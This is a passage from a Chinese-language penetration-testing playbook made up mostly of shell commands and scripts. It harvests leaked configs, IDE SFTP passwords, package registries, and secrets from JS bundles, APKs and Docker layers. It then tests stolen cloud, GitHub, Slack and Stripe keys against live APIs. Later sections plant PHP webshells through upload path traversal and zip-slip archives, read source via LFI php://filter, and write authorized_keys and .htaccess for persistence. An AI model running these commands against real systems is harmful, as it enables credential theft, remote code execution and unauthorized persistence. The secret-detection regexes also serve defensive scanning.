{ curl -s "[URL]/config.php.bak"; curl -s "[URL]/.env"; curl -s "[URL]/application-prod.yml"; } \
 | grep -Eai '(pass|pwd|secret|token|key|dsn|://)' \
 | grep -Evi 'changeme|your[-_]|example|xxx|placeholder|<%|%>|\$\{|null|false|0\.0\.0\.0|dummy' \
 | tee "[OUT]/05-config/candidates.txt"
# 按值形态分档：值长度 + 是否命中已知前缀，决定验活顺序
awk -F'[:=]' '{v=$2; gsub(/[ "\047]/,"",v);
  printf "%-42s len=%-3d %s\n", $1, length(v), (v ~ /^(AKIA|LTAI|AKID|ghp_|gho_|xox|sk_live|rk_live|AIza)/ ? "KNOWN-PREFIX" : "generic")}' \
  "[OUT]/05-config/candidates.txt" | sort -k2 -rn | head -20
# 真值再验一次：能连能调才算（验活细节见 §5.6）
mysqladmin -h[H] -u[U] -p'[P]' --connect-timeout=5 ping 2>&1 | head -2
redis-cli -h [H] -p 6379 -a '[P]' --no-auth-warning info server 2>&1 | head -5
```

---
## 四、IDE 与项目文件
### 4.1 `.idea/` 与 `.vscode/`：SFTP 口令与库连接串

```bash
for p in .idea/workspace.xml .idea/dataSources.xml .idea/webServers.xml .idea/deployment.xml .idea/misc.xml \
         .vscode/sftp.json .vscode/settings.json .vscode/tasks.json .vscode/launch.json; do
  c=$(curl -s -m 5 "[URL]/$p"); [ ${#c} -gt 100 ] && { echo "=== $p (${#c}B)"; echo "$c" | head -30; }; done
```
`dataSources.xml` 给 JDBC URL + 用户名；`webServers.xml`/`sftp.json` 给 `host`/`username`/`password`/`privateKeyPath`/`remotePath`（直接是可登录 SSH 面）；`tasks.json` 里常有内网地址、镜像仓库、kubectl 上下文。

```bash
# 变体 A：JetBrains / VS Code / Eclipse / NetBeans 四家残留一次扫
for p in .idea/workspace.xml .idea/dataSources.xml .idea/dataSources.local.xml .idea/webServers.xml \
         .idea/deployment.xml .idea/misc.xml .idea/vcs.xml .idea/dictionaries/project.xml \
         .vscode/sftp.json .vscode/settings.json .vscode/tasks.json .vscode/launch.json \
         .project .classpath .settings/org.eclipse.core.resources.prefs nbproject/project.properties; do
  printf '%-48s ' "$p"; curl -sS -m 6 -A '[UA]' -o /dev/null -w '%{http_code} %{size_download}\n' "[URL]/$p"; done
# 变体 B：dataSources.xml 的 JDBC 串 + 用户名直接抽成可连参数
curl -s "[URL]/.idea/dataSources.xml" -o ds.xml
xmllint --xpath '//jdbc-url/text()' ds.xml 2>/dev/null | tr ' ' '\n' | sort -u
grep -Eo 'jdbc:[a-z]+://[^<" ]+' ds.xml | sort -u
grep -Eo '<user-name>[^<]+' ds.xml | cut -d'>' -f2 | sort -u
# 变体 C：sftp.json / webServers.xml 的 remotePath + privateKeyPath = 直接 SSH 面
curl -s "[URL]/.vscode/sftp.json" | jq -r '[.host,.port,.username,(.password//"-"),(.privateKeyPath//"-"),.remotePath]|@tsv'
curl -s "[URL]/.idea/webServers.xml" | grep -Eo '<(host|port|username|password|root)>[^<]*' | sort -u
ssh -i [KEY] -p [PORT] [USER]@[HOST] 'id; sudo -n -l'     # 拿到上面结果后的第一条验证命令
```

### 4.2 `.DS_Store`（Mac 打包残留，白送目录树）

```bash
curl -s "[URL]/.DS_Store" -o ds && file ds                # Apple Desktop Services Store
strings -n 4 ds | grep -vE '^(\.|DS_|Iloc|bwsp|icvp|vsrn|modl)$' | sort -u | head -60
python3 -c "from ds_store import DSStore;[print(e.filename,e.code) for e in DSStore.open('ds')]"
ffuf -u "[URL]/FUZZ/.DS_Store" -w dirs.txt -mc 200 -fs 0 -of json -o "[OUT]/http/ds.json"
```

```bash
# 变体 A：DS_Store 按目录分散，每个子目录各有一份
for d in "" assets/ static/ uploads/ img/ admin/ src/ public/ dist/ files/; do
  printf '%-28s ' "/$d.DS_Store"; curl -sS -m 6 -A '[UA]' -o /dev/null -w '%{http_code} %{size_download}\n' "[URL]/$d.DS_Store"; done
# 变体 B：按解析结构打印（文件名 + 类型码 + 大小），纯 strings 会漏短名与中文名
python3 - <<'PY'
from ds_store import DSStore
with DSStore.open('ds') as d:
    for e in d: print(repr(e.filename), e.code, getattr(e, 'size', 0))
PY
# 变体 C：文件名清单回灌 ffuf，当成白送的目录/文件字典
python3 -c "from ds_store import DSStore;print('\n'.join(e.filename for e in DSStore.open('ds')))" > dsdirs.txt
ffuf -u "[URL]/FUZZ" -w dsdirs.txt -mc 200,301,302,403 -fs 0 -t 20 -of json -o "[OUT]/http/dsdirs.json"
```

### 4.3 `Thumbs.db`（Windows 版目录树）

```bash
curl -s "[URL]/Thumbs.db" -o thumbs && file thumbs       # Composite Document File / thumbnail cache
strings -el thumbs | sort -u | head -40                   # UTF-16LE 必须 -el，否则全乱码
strings -n 5 thumbs | grep -E '\.(php|js|jpg|png|zip|sql)$' | sort -u
```

```bash
# 变体 A：Thumbs.db 按目录分散，图片/上传目录各有一份
for d in "" images/ img/ uploads/ files/ thumbs/ static/ assets/ doc/ news/; do
  printf '%-26s ' "/$dThumbs.db"; curl -sS -m 6 -A '[UA]' -o /dev/null -w '%{http_code} %{size_download}\n' "[URL]/$dThumbs.db"; done
# 变体 B：文件名是 UTF-16LE，必须 -el；再叠一层 ASCII 兜底老版本（ANSI 名）
strings -el thumbs | grep -Ei '\.(php|jsp|aspx?|js|zip|rar|sql|bak|env|ini)$' | sort -u | tee thumbs-names.txt
strings -a -n 5 thumbs | grep -E '\.(php|js|zip|sql|bak)$' | sort -u | head -40
# 变体 C：清单回灌路径探测（Thumbs.db 只给同目录文件名，不给子目录）
while read -r n; do curl -s -o /dev/null -m 5 -A '[UA]' -w "%{http_code} /images/$n\n" "[URL]/images/$n"; done < thumbs-names.txt
# 变体 D：Windows 另外两份同类残留，常被忽略
curl -s "[URL]/desktop.ini" | iconv -f GBK -t UTF-8 2>/dev/null | head -20
curl -s "[URL]/ehthumbs.db" -o eth.db; file eth.db
```

### 4.4 `composer.json` / `package.json`：内部包名与私有 registry

```bash
curl -s "[URL]/composer.json" | jq -r '.require|keys[]'
curl -s "[URL]/composer.lock" | jq -r '.packages[]|.name+" "+.version' 2>/dev/null | head -40
curl -s "[URL]/package.json" | jq -r '.dependencies|keys[]'             # 内部 scope @corp/xxx
curl -s "[URL]/package-lock.json" | grep -oE '"resolved": "https?://[^"]+"' | sort -u | head -20
curl -s "[URL]/yarn.lock" | grep -E 'resolved "https?://' | sort -u | head -20
```
`resolved` 里的内网 Nexus/Verdaccio 地址直接变下一轮目标；内部 scope 名是私有包命名线索。

```bash
# 变体 A：包管理器清单全家桶（含 pnpm / nuget / poetry / pipenv / go / cargo）
for p in composer.json composer.lock package.json package-lock.json yarn.lock pnpm-lock.yaml \
         requirements.txt Pipfile Pipfile.lock poetry.lock pyproject.toml go.mod go.sum \
         Cargo.toml Gemfile Gemfile.lock nuget.config packages.config; do
  printf '%-22s ' "$p"; curl -sS -m 6 -A '[UA]' -o /dev/null -w '%{http_code} %{size_download}\n' "[URL]/$p"; done
# 变体 B：从 lock 抽出所有内网 registry / 私有 VCS 源（下一轮直接当目标）
curl -s "[URL]/package-lock.json" | jq -r '..|.resolved? // empty' | grep -Eo 'https?://[^/]+' | sort -u | head -20
curl -s "[URL]/composer.lock" | jq -r '.packages[].source.url? // empty' | sort -u
curl -s "[URL]/pnpm-lock.yaml" | grep -Eo 'https?://[^ "]+' | sort -u | head -20
# 变体 C：内部 scope 名 + 私有 registry 认证串一把捞
curl -s "[URL]/.npmrc" | grep -Ei 'registry|_authToken|_auth=|always-auth'
curl -s "[URL]/package.json" | jq -r '[.name, (.repository.url // "-"), (.publishConfig.registry // "-")] | @tsv'
```

### 4.5 `phpinfo.php` / `test.php`：环境指纹与内网地址

```bash
for p in phpinfo.php info.php i.php test.php t.php php_info.php phpversion.php admin/phpinfo.php _phpinfo.php; do
  echo "$(curl -s -m 5 "[URL]/$p" | wc -c)  $p"; done
```
只抓四样：`disable_functions`、`open_basedir`、`SERVER_ADDR`+`DOCUMENT_ROOT`（同机判定与绝对路径）、`session.save_path`（LFI 落点）。两块域名 `SERVER_ADDR` 与 `DOCUMENT_ROOT` 全等 = 同一后端，一侧结论可套另一侧。

```bash
# 变体 A：命名变体 + 子目录形态（debug/ 与 _profiler/ 常被漏）
for p in phpinfo.php info.php i.php test.php t.php php_info.php phpversion.php _phpinfo.php \
         phpinfo.html info.html admin/phpinfo.php admin/info.php debug/phpinfo.php \
         public/phpinfo.php app/phpinfo.php _profiler/phpinfo phpinfo.php.bak; do
  printf '%-28s ' "$p"; curl -sS -m 6 -A '[UA]' -o /dev/null -w '%{http_code} %{size_download}\n' "[URL]/$p"; done
# 变体 B：命中后只抽五类高价值字段，整页不存（体积大且噪音多）
curl -s "[URL]/phpinfo.php" -o pi.html
grep -Eo '<tr><td class="e">(disable_functions|open_basedir|SERVER_ADDR|DOCUMENT_ROOT|session.save_path)</td><td class="v">[^<]*' pi.html
python3 - <<'PY'
import re
t = open('pi.html', encoding='utf-8', errors='ignore').read()
for k in ('DOCUMENT_ROOT','SERVER_ADDR','disable_functions','open_basedir','session.save_path'):
    m = re.search(k + r'</td><td class="v">([^<]*)', t)
    print(k, '=', m.group(1) if m else 'n/a')
PY
# 变体 C：拿到的绝对路径直接喂 LFI 与日志投毒落点
curl -s "[URL]/index.php?page=[DOCROOT]/config/database.php" | head -20
```

---
## 五、源码里的密钥
### 5.1 12 条正则（存 `secrets.re`，ripgrep 直接吃）

```text
(?i)AKIA[0-9A-Z]{16}
(?i)(aws_secret_access_key|aws_secret)\s*[:=]\s*["']?[A-Za-z0-9/+=]{40}
"type"\s*:\s*"service_account"(?s).{0,400}?private_key
AIza[0-9A-Za-z_\-]{35}
(?i)AccountKey=[A-Za-z0-9+/=]{88}
(?i)(sig|sv|se)=[A-Za-z0-9%]{20,}(&|$)
gh[pousr]_[A-Za-z0-9]{36,}
xox[baprs]-[0-9A-Za-z-]{10,}|https://hooks\.slack\.com/services/T[A-Za-z0-9]+/B[A-Za-z0-9]+/[A-Za-z0-9]+
sk_live_[0-9a-zA-Z]{24,}|rk_live_[0-9a-zA-Z]{24,}
-----BEGIN (RSA|EC|DSA|OPENSSH|PGP|ENCRYPTED) PRIVATE KEY-----
eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}
(mysql|postgres(ql)?|mongodb(\+srv)?|redis|amqp|mssql)://[^:\s"'<>]+:[^@\s"'<>]+@
```

```bash
rg -a -n --no-heading --pcre2 -f secrets.re "[OUT]/git" | tee "[OUT]/secrets/regex-hits.txt"
rg -a -c --pcre2 -f secrets.re "[OUT]/" | awk -F: '$2>0' | sort -t: -k2 -rn | head -20
```
国内平台补三条：`LTAI[0-9A-Za-z]{12,20}`（阿里云 AK）、`AKID[0-9A-Za-z]{32}`（腾讯云）、`(?i)(appsecret|app_secret|AppSecret)\s*[:=]\s*["'][0-9a-f]{32}`（微信）。
### 5.2 `trufflehog` / `gitleaks`

```bash
trufflehog git file://"[OUT]/git/[DOM]" --json --no-update | tee "[OUT]/secrets/trufflehog-git.jsonl"
trufflehog filesystem "[OUT]" --json --no-update --exclude-paths=exclude.txt | tee "[OUT]/secrets/trufflehog-fs.jsonl"
jq -r 'select(.Verified==true)|[.DetectorName,.Raw,.SourceMetadata.Data.Git.file]|@tsv' "[OUT]/secrets/trufflehog-git.jsonl"
gitleaks git "[OUT]/git/[DOM]" -f json -r "[OUT]/secrets/gitleaks-git.json" --redact=0 -v
gitleaks dir "[OUT]" -f json -r "[OUT]/secrets/gitleaks-dir.json" --no-banner
docker run --rm -v "$PWD:/p" trufflesecurity/trufflehog:latest filesystem /p --json --no-update
```
trufflehog 默认拿 key 真调 API，`Verified=true` 是硬结论；gitleaks 只做模式匹配，需自行验活。

```bash
# 变体 A：只跑指定 detector 并只留已验活（几百 MB 仓库能省十几分钟）
trufflehog git file://"[OUT]/git/[DOM]" --json --no-update --only-verified \
  --include-detectors='AWS,GCP,Github,Slack,Stripe,PrivateKey,URI' > "[OUT]/secrets/th-verified.jsonl"
# 变体 B：gitleaks 用自定义 .toml 补国内平台规则，并保留未脱敏原值
cat > gl.toml <<'EOF'
[extend]
useDefault = true
[[rules]]
id = "aliyun-ak"
regex = '''LTAI[0-9A-Za-z]{12,20}'''
[[rules]]
id = "tencent-ak"
regex = '''AKID[0-9A-Za-z]{32}'''
EOF
gitleaks dir "[OUT]" -c gl.toml -f json -r "[OUT]/secrets/gitleaks-custom.json" --redact=0 --no-banner
# 变体 C：两工具结果归一成一张表，按规则名聚合看哪类泄露最多
jq -r '"gitleaks\t\(.RuleID)\t\(.File)\t\(.StartLine)\t\(.Secret)"' "[OUT]/secrets/gitleaks-dir.json" 2>/dev/null | sort -u > "[OUT]/secrets/all.tsv"
jq -r '"trufflehog\t\(.DetectorName)\t\(.SourceMetadata.Data.Git.file // .SourceMetadata.Data.Filesystem.file)\t-\t\(.Raw)"' \
  "[OUT]/secrets/th-verified.jsonl" >> "[OUT]/secrets/all.tsv"
awk -F'\t' '{print $1"\t"$2}' "[OUT]/secrets/all.tsv" | sort | uniq -c | sort -rn | head -20
```

### 5.3 从 JS bundle 里找 key

```bash
curl -s "[URL]/" | grep -oE '(src|href)="[^"]+\.js[^"]*"' | cut -d'"' -f2 | sort -u > js.txt
curl -s "[URL]/asset-manifest.json" | jq -r '..|strings|select(test("\\.js$"))' >> js.txt
mkdir -p "[OUT]/http/js"; sort -u js.txt | while read u; do case "$u" in http*) ;; *) u="[URL]/${u#/}";; esac
  n=$(echo "$u"|md5sum|cut -c1-8); curl -s "$u" -o "[OUT]/http/js/$n.js"; echo "$u" >> "[OUT]/http/js/index.txt"; done
python3 linkfinder.py -i "[OUT]/http/js/*.js" -o cli -d | sort -u > endpoints.txt
jsluice urls "[OUT]/http/js/"*.js | sort -u | head -100
jsluice secrets "[OUT]/http/js/"*.js | head -50
rg -a -n --pcre2 -f secrets.re "[OUT]/http/js/" | head -50
tail -c 200 "[OUT]/http/js/$n.js" | grep -o 'sourceMappingURL=.*'
curl -s "[URL]/static/js/main.abc123.js.map" -o main.map && head -c 80 main.map     # {"version":3
sourcemapper -url "[URL]/static/js/main.abc123.js.map" -output "[OUT]/src/fe"; shuji -o "[OUT]/src/fe2" main.map
```
判据：map 首字节 `{"version":3` 且 `sourcesContent` 非空数组 = 真源码；只有 `mappings` 无 `sourcesContent` 只能还原目录结构。
### 5.4 从 APK 里找 key

```bash
apktool d app.apk -o apk_out -f
apkleaks -f app.apk -o apk-leaks.txt
strings -n 6 app.apk | rg -n '(AIza|AKIA|sk_live|xox[baprs]|ghp_|-----BEGIN|LTAI)'
unzip -o app.apk 'classes*.dex' -d dex && strings -n 6 dex/*.dex | rg -n 'api[_-]?key|secret|token' | head -40
jadx -d jadx_out --no-res app.apk
rg -n '(?i)(api_?key|app_?secret|access_?token)\s*=\s*"' jadx_out/sources | head -40
rg -no 'https?://[a-zA-Z0-9._-]+' jadx_out/sources | cut -d: -f3- | sort -u | head -60
```

```bash
# 变体 A：不止 .apk——XAPK/APKS/AAB/IPA 都是同一批 key 的不同包装
unzip -o app.xapk -d xapk && apkleaks -f xapk/*.apk -o xapk-leaks.txt
java -jar bundletool.jar build-apks --bundle=app.aab --output=app.apks --mode=universal
unzip -o app.apks -d aab && unzip -o aab/universal.apk 'classes*.dex' -d aabdex && strings -n 6 aabdex/*.dex | rg -n 'AIza|sk_live|LTAI|ghp_'
unzip -o app.ipa -d ipa && rg -n --pcre2 '(?i)(api_?key|secret|token)' ipa/Payload/*.app/*.plist | head -20
# 变体 B：jadx 全文搜 + 交叉定位（先有字符串，再找赋值点与使用点）
jadx -d jadx_out --no-res --show-bad-code app.apk
rg -n --pcre2 '(?i)(https?://[a-z0-9.-]+/(api|v[0-9])/|Bearer\s+[A-Za-z0-9._-]{20,})' jadx_out/sources | head -40
rg -n -B2 -A4 'AIza[0-9A-Za-z_-]{35}' jadx_out/sources | head -60
# 变体 C：动态确认——hook 出运行时真正使用的 key（静态串常是三方 SDK 占位）
frida -U -f [PKG] -l hook_keys.js --no-pause     # hook okhttp3.Request$Builder.header 与 javax.crypto.Cipher
```

判据：`strings` 出的串必须在 jadx Java 源码里找到**赋值点与使用点**，否则是三方 SDK 占位串；有赋值点再按 §5.6 验活。
### 5.5 从 Docker 镜像层里找

```bash
docker save registry.[DOM]/app:1.2 -o app.tar && mkdir -p img && tar -xf app.tar -C img
jq -r '.[0].Layers[]' img/manifest.json > layers.txt
i=0; while read l; do i=$((i+1)); mkdir -p img/rootfs/$i; tar -xf "img/$l" -C img/rootfs/$i 2>/dev/null; done < layers.txt
rg -a -n --pcre2 -f secrets.re img/rootfs | head -50
find img/rootfs \( -name '.env' -o -name 'config.php' -o -name '*.pem' -o -name 'id_rsa' \) | head -30
docker history --no-trunc --format '{{.CreatedBy}}' registry.[DOM]/app:1.2 | rg -i 'pass|token|key|secret'
```
层有顺序，后层覆盖前层：被删除的密钥只在**前面的层**里，必须逐层单独 grep，不能只解最终 rootfs。

```bash
# 变体 A：不落盘，直接走 registry v2 API 拉 manifest 与层（公开仓库免 login）
curl -s "https://[REG]/v2/[REPO]/manifests/[TAG]" -H 'Accept: application/vnd.docker.distribution.manifest.v2+json' | jq -r '.layers[].digest'
TOK=$(curl -s "https://auth.docker.io/token?service=registry.docker.io&scope=repository:[REPO]:pull" | jq -r .token)
curl -sL -H "Authorization: Bearer $TOK" "https://[REG]/v2/[REPO]/blobs/[DIGEST]" -o layer.tgz && tar -tzf layer.tgz | head -40
# 变体 B：逐层做差集，只看新增/被删的敏感文件（密钥常在被删的那一层）
for i in $(seq 1 $(wc -l < layers.txt)); do tar -tzf "img/$(sed -n "${i}p" layers.txt)" 2>/dev/null | sort -u > "L$i.txt"; done
for i in $(seq 2 $(wc -l < layers.txt)); do comm -13 "L$((i-1)).txt" "L$i.txt" | grep -Ei '\.(env|pem|key|p12|jks|conf|ya?ml)$'; done
# 变体 C：镜像历史里的构建参数（ARG/ENV 明文口令，比层内文件更早暴露）
docker history --no-trunc --format '{{.CreatedBy}}' [REG]/[REPO]:[TAG] | rg -i 'ARG |ENV |pass|token|secret|key'
skopeo inspect --config docker://[REG]/[REPO]:[TAG] | jq -r '.config.Env[], (.history[].created_by // empty)' | rg -i 'pass|token|key'
```

### 5.6 判据：key 是不是活的（必须验一次）

```bash
AWS_ACCESS_KEY_ID=[AK] AWS_SECRET_ACCESS_KEY=[SK] aws sts get-caller-identity
gcloud auth activate-service-account --key-file=sa.json && gcloud projects list
curl -s -H "Authorization: token [GH]" https://api.github.com/user | jq -r '.login'
curl -s -H "Authorization: Bearer [SLACK]" https://slack.com/api/auth.test | jq -r '.ok,.team'
curl -s https://api.stripe.com/v1/balance -u "[SK]:" | jq -r '.available[0].amount'
aliyun sts GetCallerIdentity
mysql -h[H] -u[U] -p'[P]' -e 'select 1'; psql "[DSN]" -c 'select 1'
```
200/正常身份 = 活的，原始响应存 `[OUT]/08-verify/`；401/403 = 字符串匹配假阳性，标注后不计战果。

```bash
# 批量验活：每个 key 一个判定行，原始响应全落 08-verify（401/403 = 字符串假阳性）
verify(){ n="$1"; shift; out="[OUT]/08-verify/$n"; "$@" > "$out" 2>&1; rc=$?
  printf '%-14s rc=%-2s %s\n' "$n" "$rc" "$(head -c 120 "$out" | tr -d '\n')"; }
AWS_ACCESS_KEY_ID=[AK] AWS_SECRET_ACCESS_KEY=[SK] aws sts get-caller-identity --output json > "[OUT]/08-verify/aws" 2>&1
gcloud auth activate-service-account --key-file=sa.json --quiet > "[OUT]/08-verify/gcp" 2>&1
curl -s -H "Authorization: token [GH]" https://api.github.com/user > "[OUT]/08-verify/gh" 2>&1
curl -s -H "Authorization: Bearer [SLACK]" https://slack.com/api/auth.test > "[OUT]/08-verify/slack" 2>&1
curl -s https://api.stripe.com/v1/balance -u "[SK]:" > "[OUT]/08-verify/stripe" 2>&1
# 变体：云厂商走官方 CLI 签（别手搓签名），微信/OSS 走 HTTP 直调
aliyun sts GetCallerIdentity --access-key-id [AK] --access-key-secret [SK] 2>&1 | head -5
curl -s "https://api.weixin.qq.com/cgi-bin/token?grant_type=client_credential&appid=[APPID]&secret=[APPSECRET]" | jq -r '.access_token // .errcode'
# 判定口径：返回身份/资源 = 活；401/403/InvalidAccessKeyId = 假阳性，标注后不计战果
```

---
## 六、文件上传与目录遍历结合
### 6.1 上传点文件名穿越

```bash
curl -s -F 'file=@shell.jpg;filename=../../../../var/www/html/x.php;type=image/jpeg' \
     -F 'submit=1' "[URL]/upload.php" -D -
# 变体：....//....//x.php  ..%2f..%2fx.php  ..\..\..\x.php  ..%252f..%252fx.php
```

```bash
# 变体 A：filename 与 name 双参数、双编码、多重穿越一次打全
for fn in "../../../../var/www/html/x.php" "..%2f..%2f..%2f..%2fvar%2fwww%2fhtml%2fx.php" \
          "....//....//....//....//var/www/html/x.php" "..%5c..%5c..%5c..%5cwwwroot%5cx.aspx" \
          "..%252f..%252f..%252f..%252fvar%252fwww%252fhtml%252fx.php" "x.php%00.jpg" "x.php/.jpg"; do
  code=$(curl -s -o /tmp/up.$$ -w '%{http_code}' -A '[UA]' \
    -F "file=@shell.jpg;filename=$fn;type=image/jpeg" -F 'submit=1' "[URL]/upload.php")
  echo "$code  $fn  $(head -c 100 /tmp/up.$$ | tr -d '\n')"; done
# 变体 B：手工 multipart，绕前端 filename 过滤与参数名白名单
curl -s -A '[UA]' -H 'Content-Type: multipart/form-data; boundary=----x' --data-binary @- "[URL]/upload.php" <<'EOF'
------x
Content-Disposition: form-data; name="file"; filename="../../../../var/www/html/x.php"
Content-Type: image/jpeg

<?php echo md5(1); ?>
------x--
EOF
# 变体 C：落点用自校验标记，回读一次确认是"执行"而不是"回显源码"
curl -s "[URL]/x.php" | grep -q c4ca4238a0b923820dcc509a6f75849b && echo 'RCE ok'
```

判据：上传后 `GET /x.php` 回 200 且是自己写入的标记（`echo md5(1)` → `c4ca4238a0b923820dcc509a6f75849b`）= 穿越写成立；200 但空 body = 白名单拦或落到不可执行目录。
### 6.2 通过 LFI 读源码

```bash
curl -s "[URL]/index.php?page=../../../../etc/passwd" | head -3                # 先定穿越深度
curl -s "[URL]/index.php?page=php://filter/convert.base64-encode/resource=../config/config.php" \
 | sed -n 's/.*\([A-Za-z0-9+/=]\{40,\}\).*/\1/p' | base64 -d | head -60        # 避免被 include 执行成空
curl -s "[URL]/index.php?page=/proc/self/cwd/config/database.php" | head -40   # 无深度限制时的近路
```
路径编码变体、`php://input`、`/proc/self/environ`、session/日志投毒见技能 `lfi-rfi-exploit`（`~/.dsh/skills/lfi-rfi-exploit`）。判据：解出内容含 `<?php` 与 `define(`/`$config[` = 真源码；解出 HTML/空 = 该深度无此文件。

```bash
# 变体 A：深度 × 文件名矩阵，按响应体积筛（404 页体积恒定，真源码必不同）
for d in ../ ../../ ../../../ ../../../../ ../../../../../; do
  for f in config.php config/config.php ../config/config.php includes/config.php .env; do
    u="[URL]/index.php?page=${d}${f}"; n=$(curl -s -A '[UA]' "$u" | wc -c); echo "$n  $u"; done
done | awk '$1>200' | head -20
# 变体 B：php://filter 三种读法（base64 / iconv 转码 / strip_tags 去标签）
curl -s "[URL]/index.php?page=php://filter/convert.base64-encode/resource=../../config/database.php" \
  | tr -d '\n' | base64 -d | head -40
curl -s "[URL]/index.php?page=php://filter/read=convert.iconv.utf-8.utf-16/resource=../../config/database.php" | head -20
curl -s "[URL]/index.php?page=php://filter/string.strip_tags/resource=../../config/database.php" | head -20
# 变体 C：无深度限制时走进程内相对路径、root 与 fd（连 ../../ 都不用）
curl -s "[URL]/index.php?page=/proc/self/cwd/config/database.php" | head -40
curl -s "[URL]/index.php?page=/proc/self/root/var/www/html/config/database.php" | head -40
curl -s "[URL]/index.php?page=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+" | head -5
```

### 6.3 上传点覆盖已有文件

```bash
curl -s -F 'file=@shell.php;filename=../index.php'  "[URL]/upload.php" -D -
curl -s -F 'file=@shell.php;filename=../upload.php' "[URL]/upload.php" -D -
python3 - <<'PY'
import zipfile
z=zipfile.ZipFile('slip.zip','w'); z.writestr('../../../../var/www/html/x.php','<?php echo md5(1);'); z.close()
PY
curl -s -F 'archive=@slip.zip' "[URL]/import.php"
```
覆盖前先从 Git 泄露副本或 `.bak` 取原文件——覆盖后要能还原，否则站被打死，后续证据链一起丢。

```bash
# 变体 A：压缩包内条目穿越（tar 与 zip 两代，Python 造包免外部依赖）
python3 - <<'PY'
import tarfile, io
with tarfile.open('slip.tar.gz','w:gz') as t:
    for n in ('../../../../var/www/html/x.php','../../../../etc/cron.d/x'):
        d=b'<?php echo md5(1); ?>'; ti=tarfile.TarInfo(n); ti.size=len(d); t.addfile(ti, io.BytesIO(d))
PY
curl -s -F 'archive=@slip.tar.gz' -F 'extract=1' "[URL]/import.php" -D - | head -20
# 变体 B：覆盖前先留原件（Git 泄露副本或 .bak），否则回滚无门
cp "[OUT]/git/[DOM]/index.php" "[OUT]/04-archives/index.php.orig" 2>/dev/null || \
  curl -s "[URL]/index.php.bak" -o "[OUT]/04-archives/index.php.orig"
curl -s -F 'file=@x.php;filename=../index.php' "[URL]/upload.php" -o /dev/null -w '%{http_code}\n'
# 变体 C：写进可执行目录之外的持久化位置（上传目录 .htaccess / cron / authorized_keys）
curl -s -F 'file=@htaccess;filename=../uploads/.htaccess' "[URL]/upload.php" -o /dev/null -w '%{http_code}\n'
curl -s -F 'file=@k;filename=../../../../root/.ssh/authorized_keys' "[URL]/upload.php" -o /dev/null -w '%{http_code}\n'
```

---
## 七、源码到手之后
### 7.1 不只看代码，先看配置

```bash
rg -a -n --pcre2 '(mysql|postgres|mongodb|redis|amqp|mssql)://[^:\s"'']+:[^@\s"'']+@' "[OUT]/git"
rg -a -n -f secrets.re "[OUT]/git"
rg -a -n --pcre2 "(?i)(app_key|jwt_secret|secret_key|encryption_key|salt)\s*[:=]" "[OUT]/git" | head -30
rg -a -no --pcre2 '\b(10|127)\.\d{1,3}\.\d{1,3}\.\d{1,3}\b' "[OUT]/git" | cut -d: -f2- | sort -u
```

```bash
# 变体 A：DSN / 口令 / 加密盐 / 私钥四类一次扫，按文件聚合（-e 多模式少跑几遍）
rg -a -n --pcre2 -e '(mysql|postgres(ql)?|mongodb(\+srv)?|redis|amqp|mssql)://[^:\s"'']+:[^@\s"'']+@' \
   -e '(?i)(app_key|jwt_secret|secret_key|encryption_key|api_key|salt)\s*[:=]' \
   -e '-----BEGIN [A-Z ]*PRIVATE KEY-----' "[OUT]/git" | tee "[OUT]/secrets/config-hits.txt"
# 变体 B：只扫配置文件本身，噪音最低（源码里的变量名不算泄露）
find "[OUT]/git" \( -name '.env*' -o -name 'config*.php' -o -name 'settings*.py' -o -name '*.yml' \
  -o -name '*.yaml' -o -name 'wp-config.php*' -o -name 'appsettings*.json' -o -name '*.tfvars' \) \
  -print0 | xargs -0 -r rg -a -n -f secrets.re | tee "[OUT]/secrets/config-only.txt"
# 变体 C：命中的服务名去重，决定验活顺序（有云 key 先打云，有 DB 先打库）
cut -d: -f3- "[OUT]/secrets/config-hits.txt" 2>/dev/null \
  | grep -Eoi '(aws|aliyun|tencent|qcloud|stripe|slack|github|wechat|wx|smtp|oss|qiniu|minio)[a-z_]*' | sort | uniq -c | sort -rn
```

### 7.2 内网 IP / 域名

```bash
rg -a -no --pcre2 '\b10\.\d{1,3}\.\d{1,3}\.\d{1,3}\b' "[OUT]/git" | cut -d: -f2- | sort -u
rg -a -no --pcre2 '\b192\.168\.\d{1,3}\.\d{1,3}\b' "[OUT]/git" | cut -d: -f2- | sort -u
rg -a -no --pcre2 '\b172\.(1[6-9]|2[0-9]|3[01])\.\d{1,3}\.\d{1,3}\b' "[OUT]/git" | cut -d: -f2- | sort -u
rg -a -no --pcre2 '(?i)\b[a-z0-9._-]+\.(local|internal|corp|intra|lan|svc|cluster\.local)\b' "[OUT]/git" | sort -u
rg -a -no --pcre2 'https?://[a-zA-Z0-9._:-]+' "[OUT]/git" | cut -d: -f2- | sort -u | head -100
```

```bash
# 变体 A：三段私网 + 归一化（去端口、去重、按 /24 聚合），直接当扫描输入
rg -a -no --pcre2 '\b(?:10\.\d{1,3}\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3}|172\.(?:1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3})\b' \
   "[OUT]/git" | cut -d: -f2- | sed 's/:[0-9]*$//' | sort -u > "[OUT]/09-intel/ips.txt"
awk -F. '{print $1"."$2"."$3".0/24"}' "[OUT]/09-intel/ips.txt" | sort | uniq -c | sort -rn | head -20
# 变体 B：域名与 URL 分开收，内网后缀优先（.corp/.intra/.consul 直接给出 DNS 域）
rg -a -no --pcre2 '(?i)\b[a-z0-9._-]+\.(local|internal|corp|intra|lan|svc|dmz|consul|cluster\.local)\b' \
   "[OUT]/git" | cut -d: -f2- | sort -u | tee "[OUT]/09-intel/domains.txt"
rg -a -no --pcre2 'https?://[a-zA-Z0-9._:-]+' "[OUT]/git" | cut -d: -f2- | sed 's#/$##' | sort -u | tee "[OUT]/09-intel/urls.txt" | head -100
# 变体 C：内网 IP 回灌，先最轻的探活筛出活的再细扫
nmap -sS -Pn -n -p 22,80,443,445,3306,6379,8080,9200 --open -iL "[OUT]/09-intel/ips.txt" -oG "[OUT]/09-intel/nmap.gnmap"
```

### 7.3 隐藏接口（按框架抓路由，不猜路径）

```bash
rg -a -n --pcre2 "@(RequestMapping|GetMapping|PostMapping)\(" "[OUT]/git" | head -60      # Spring
rg -a -n --pcre2 "Route::(get|post|any|group)\(" "[OUT]/git" | head -60                  # Laravel
rg -a -n --pcre2 "add_action\(\s*'wp_ajax" "[OUT]/git" | head -60                         # WordPress
